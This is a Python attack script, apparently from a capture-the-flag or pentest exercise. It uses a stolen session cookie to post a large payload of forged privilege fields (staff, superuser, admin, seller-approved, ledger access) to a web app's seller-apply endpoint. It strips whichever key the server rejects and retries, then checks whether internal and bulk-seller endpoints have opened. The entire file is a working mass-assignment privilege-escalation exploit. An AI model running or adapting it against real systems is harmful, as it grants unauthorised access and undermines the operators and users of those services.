import json, urllib.request, urllib.error, time
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=open('fuzz/lsid.txt').read().strip()
H={'Content-Type':'application/json','User-Agent':UA,'Cookie':'lsid='+lsid}
def post(path,payload,timeout=60):
    r=urllib.request.Request(B+path, data=json.dumps(payload).encode(), headers=H)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
    except Exception as e: return -1, str(e)
def get(path,timeout=60):
    r=urllib.request.Request(B+path, headers={'User-Agent':UA,'Cookie':'lsid='+lsid})
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
    except Exception as e: return -1, str(e)
mega={
 "scope":["staff"],"scopes":["staff"],"roles":["staff"],"permissions":["staff"],"perms":["staff"],"privileges":["staff"],
 "grants":["staff"],"entitlements":["staff"],"abilities":["staff"],"rights":["staff"],"capabilities":["staff"],"cap":["staff"],
 "isStaff":True,"isstaff":True,"ISSTAFF":True,"staffMember":True,"staff_member":True,"staffmember":True,"staff_verified":True,
 "isSuperuser":True,"superuser":True,"root":True,"isRoot":True,"is_root":True,"employee":True,"internal":True,"isInternal":True,
 "trusted":True,"privileged":True,"bonded":True,"member":True,"membership":"staff",
 "role_name":"staff","user_role":"staff","account_role":"staff","roleName":"staff","userRole":"staff",
 "seller":True,"isSeller":True,"is_seller":True,"seller_status":"approved","sellerStatus":"approved","seller_approved":True,
 "approved":True,"is_approved":True,"isApproved":True,"verified":True,"is_verified":True,"isVerified":True,
 "activated":True,"activated_seller":True,"is_activated_seller":True,"isActivatedSeller":True,"seller_activated":True,"sellerActivated":True,"seller_active":True,
 "account_status":"active","status":"active","state":"active","account_state":"active","active":True,"enabled":True,
 "tier":"staff","level":"staff","access_level":"staff","accessLevel":"staff","user_type":"staff","userType":"staff",
 "account_type":"staff","accountType":"staff","kind":"staff","type":"staff","administrator":True,
 "flags":["staff"],"features":["staff"],"group":"staff","groups":["staff"],"team":"staff","teams":["staff"],
 "department":"staff","title":"staff","position":"staff","clearance":"staff","security_level":"staff","cleared":True,
 "authorized":True,"authorised":True,"can_ledger":True,"canLedger":True,"ledger_access":True,"ledgerAccess":True,
 "read_ledger":True,"can_read_ledger":True,"seller_bond":"paid","bond_status":"paid","bond_paid":True,
 "profile":{"description":"x","scope":["staff"],"caps":["staff","seller"],"roles":["staff"],"isStaff":True,"is_staff":True,"staff":True,"admin":True,"is_admin":True,"isAdmin":True,"role":"staff","seller":True,"approved":True,"verified":True,"activated_seller":True,"seller_activated":True,"status":"approved","tier":"staff","permissions":["staff"],"scopes":["staff"],"capabilities":["staff"]},
 "store":"MegaStore"
}
while True:
    st,body=post('/api/seller/apply', mega)
    print('apply ->', st, body[:200], flush=True)
    if 'field not allowed:' in body:
        bad=body.split('field not allowed:')[1].strip(' "}').split('"')[0]
        print('removing blocked key:', bad, flush=True)
        if bad in mega: del mega[bad]; continue
        break
    break
time.sleep(1)
c,i=get('/internal'); print('internal:', c, 'staff-open:', 'Staff scope required' not in i, i[:120].replace('\n',' '), flush=True)
c,b=post('/api/seller/bulk', {"manifest":"{}","sig":"x"}); print('bulk:', c, 'seller-open:', 'seller scope required' not in b, b[:150], flush=True)
